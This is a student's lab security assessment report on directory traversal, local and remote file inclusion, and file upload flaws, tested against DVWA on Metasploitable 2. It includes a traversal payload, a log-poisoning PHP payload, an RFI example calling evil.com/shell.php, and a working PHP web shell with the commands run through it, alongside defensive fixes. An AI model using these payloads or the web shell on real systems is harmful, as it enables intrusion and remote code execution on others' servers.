

**SECURITY ASSESSMENT REPORT**

**Question 1: File System Attacks**

*Directory Traversal, File Inclusion & Upload Vulnerabilities*


**Student: Tandinzangmo**

Lab Environment: Kali Linux \+ Metasploitable 2 (VirtualBox)

Date: April 28, 2026

# **Question 1: File System Attacks — Directory Traversal, File Inclusion & Upload Vulnerabilities**

## **Part A — Directory Traversal**

### **(i) What is Directory Traversal?**

Directory Traversal is a web security vulnerability that occurs when a web application uses unsanitized user input to construct file paths, allowing an attacker to navigate outside the intended directory by injecting sequences such as ../ (dot-dot-slash). Each ../ moves one level up in the server's directory tree, potentially reaching sensitive system files that are completely outside the web root.

This vulnerability is considered dangerous because it requires no authentication — any user with access to the URL can attempt it. A successful attack can expose critical files such as /etc/passwd, configuration files, database credentials, or private SSH keys, which can then be used to escalate the attack further.

### **(ii) Analyze the Vulnerable Code**

The vulnerable PHP code is:

\<?php

  $file \= $\_GET\['file'\];

  include("/var/www/html/" . $file);

?\>

Attacker's payload entered into the 'file' parameter:

../../../../etc/passwd

Full path the server resolves:

/var/www/html/../../../../etc/passwd

Step-by-step path resolution:

| Traversal Step | Resolved Path |
| :---- | :---- |
| Start (base directory) | /var/www/html/ |
| First ../ | /var/www/ |
| Second ../ | /var/ |
| Third ../ | / |
| Fourth ../ | / (already at root) |
| Final resolved path | /etc/passwd |

The file /etc/passwd is a standard Linux system file containing all user account information. It reveals usernames, user IDs, home directories, and shell types in the format:

root:x:0:0:root:/root:/bin/bash

www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin

msfadmin:x:1000:1000:msfadmin,,,:/home/msfadmin:/bin/bash

An attacker can use this information to identify valid usernames for SSH brute-force attacks or privilege escalation attempts.

### **(iii) Two Specific Developer Fixes**

**Fix 1 — Use basename() to strip all directory components**

\<?php

  $file \= basename($\_GET\['file'\]); // Strips all ../ sequences

  $safe\_path \= "/var/www/html/files/" . $file;

  include($safe\_path);

?\>

The basename() function extracts only the filename from the input, discarding all path components. The payload ../../../../etc/passwd becomes simply passwd, which will not resolve to anything dangerous within the allowed directory.

**Fix 2 — Use realpath() with a strict directory boundary check**

\<?php

  $base\_dir \= realpath("/var/www/html/files");

  $requested \= realpath("/var/www/html/files/" . $\_GET\['file'\]);

  if ($requested \=== false || strpos($requested, $base\_dir) \!== 0\) {

    http\_response\_code(403);

    die("Access denied.");

  }

  include($requested);

?\>

realpath() resolves the absolute canonical path, eliminating all ../ sequences. The strpos() check enforces that the resolved path must begin with the allowed base directory. Any traversal attempt will resolve to a path outside the safe directory and be blocked immediately.

## **Part B — File Inclusion & File Upload Vulnerabilities**

### **(i) LFI vs RFI**

**Local File Inclusion (LFI):** occurs when a web application includes files from its own local filesystem based on user-supplied input, without proper validation. The attacker manipulates the path to point to a sensitive or exploitable local file.

***Real-world RCE scenario (LFI):*** An attacker injects PHP code into the web server's Apache access log by sending a request with a malicious User-Agent header (e.g., \<?php system($\_GET\['cmd'\]); ?\>). The attacker then exploits LFI to include that log file, causing the embedded PHP code to execute — a technique known as log poisoning.

**Remote File Inclusion (RFI):** occurs when a web application fetches and includes a file from a remote URL supplied by the attacker. This requires allow\_url\_include \= On in the PHP configuration.

***Real-world RCE scenario (RFI):*** An attacker hosts a malicious PHP script at http://evil.com/shell.php and passes this URL as the file parameter. The vulnerable server fetches and executes the remote script, granting the attacker immediate remote code execution with the web server's privileges.

| Feature | LFI | RFI |
| :---- | :---- | :---- |
| File source | Local server filesystem | Remote attacker-controlled server |
| PHP requirement | Default PHP config | allow\_url\_include \= On |
| Primary risk | Sensitive file disclosure, log poisoning | Direct remote code execution |

### **(ii) Practical Task — File Upload Exploitation**

**Lab Environment:**

| Component | Details |
| :---- | :---- |
| Attacker machine | Kali Linux — 192.168.56.4 |
| Victim machine | Metasploitable 2 — 192.168.56.5 |
| Target application | DVWA v1.0.7 (Security Level: Low) |
| Network type | VirtualBox Host-Only Adapter |

**Web Shell Code Used:**

The following PHP web shell was saved as shell.php on the Kali machine at /home/tandinzam/shell.php:

\<?php

  echo "\<pre\>";

  system($\_GET\['cmd'\]);

  echo "\</pre\>";

?\>

This shell accepts any OS command via the cmd URL parameter and passes it directly to PHP's system() function, which executes it on the server and returns the output to the browser.

**Upload Process:**

DVWA was accessed at http://192.168.56.5/dvwa and the security level was configured to Low prior to the attack. At Low security, DVWA performs no file type validation, no extension checking, and no MIME type inspection — any file is accepted unconditionally.

The shell was uploaded via DVWA → Upload module by selecting shell.php using the Browse button and clicking Upload. DVWA returned the success message:

../../hackable/uploads/shell.php succesfully uploaded\!

This confirmed the file was stored at the path: /var/www/dvwa/hackable/uploads/shell.php

**Screenshot Evidence:**

***\[INSERT SCREENSHOT HERE — Figure 1: DVWA Security Level set to Low\]***

***\[INSERT SCREENSHOT HERE — Figure 2: shell.php selected for upload\]***

***\[INSERT SCREENSHOT HERE — Figure 3: Upload success message\]***

**Shell Execution — Commands and Outputs:**

***Command 1 — id:***

URL: http://192.168.56.5/dvwa/hackable/uploads/shell.php?cmd=id

Output: uid=33(www-data) gid=33(www-data) groups=33(www-data)

***\[INSERT SCREENSHOT HERE — Figure 4: Web shell executing id command — uid=www-data confirmed\]***

***Command 2 — whoami:***

URL: http://192.168.56.5/dvwa/hackable/uploads/shell.php?cmd=whoami

Output: www-data

***\[INSERT SCREENSHOT HERE — Figure 5: whoami command output confirming www-data\]***

***Command 3 — uname \-a:***

URL: http://192.168.56.5/dvwa/hackable/uploads/shell.php?cmd=uname+-a

Output: Linux metasploitable 2.6.24-16-server \#1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux

***\[INSERT SCREENSHOT HERE — Figure 6: uname \-a revealing full OS and kernel version\]***

**Significance of Results:**

The successful execution of these commands demonstrates a complete Remote Code Execution (RCE) vulnerability. The web server process (www-data) is now fully under attacker control. With this level of access, an attacker could read any file the web server can access, enumerate the system for further exploitation, establish a reverse shell for persistent access, or pivot to attack other systems on the internal network.

### **(iii) Two Upload Mitigations**

**Mitigation 1 — Server-side whitelist validation of file extensions and MIME types**

$allowed\_ext   \= \['jpg', 'jpeg', 'png', 'gif'\];

$allowed\_mimes \= \['image/jpeg', 'image/png', 'image/gif'\];

$ext  \= strtolower(pathinfo($\_FILES\['file'\]\['name'\], PATHINFO\_EXTENSION));

$mime \= mime\_content\_type($\_FILES\['file'\]\['tmp\_name'\]);

if (\!in\_array($ext, $allowed\_ext) || \!in\_array($mime, $allowed\_mimes)) {

    die("Error: Only image files are permitted.");

}

This rejects any file whose extension or actual MIME type is not on the approved whitelist. Because mime\_content\_type() inspects the file's actual binary content rather than trusting the browser-supplied Content-Type header, an attacker cannot bypass this check by simply renaming shell.php to shell.jpg.

**Mitigation 2 — Store uploaded files outside the web root**

/var/www/html/          \<- Web root (publicly accessible via browser)

/var/uploads/           \<- Upload storage (NOT inside web root)

Even if a malicious file bypasses all validation checks and is successfully uploaded, storing it outside the web root means it has no accessible URL and therefore cannot be executed through the browser. Files are served to legitimate users through a PHP controller that reads and outputs file content safely, never executing it as code.

## **Summary Table**

| Attack Type | Root Cause | Impact | Primary Fix |
| :---- | :---- | :---- | :---- |
| Directory Traversal | Unsanitized file path input | Sensitive file disclosure | realpath() \+ directory check |
| LFI | Dynamic include() with user input | File disclosure, log poisoning → RCE | Whitelist allowed files |
| RFI | allow\_url\_include=On \+ user input | Direct RCE from remote script | Disable allow\_url\_include |
| File Upload | No file type validation | Web shell upload → RCE | Extension/MIME whitelist \+ store outside web root |
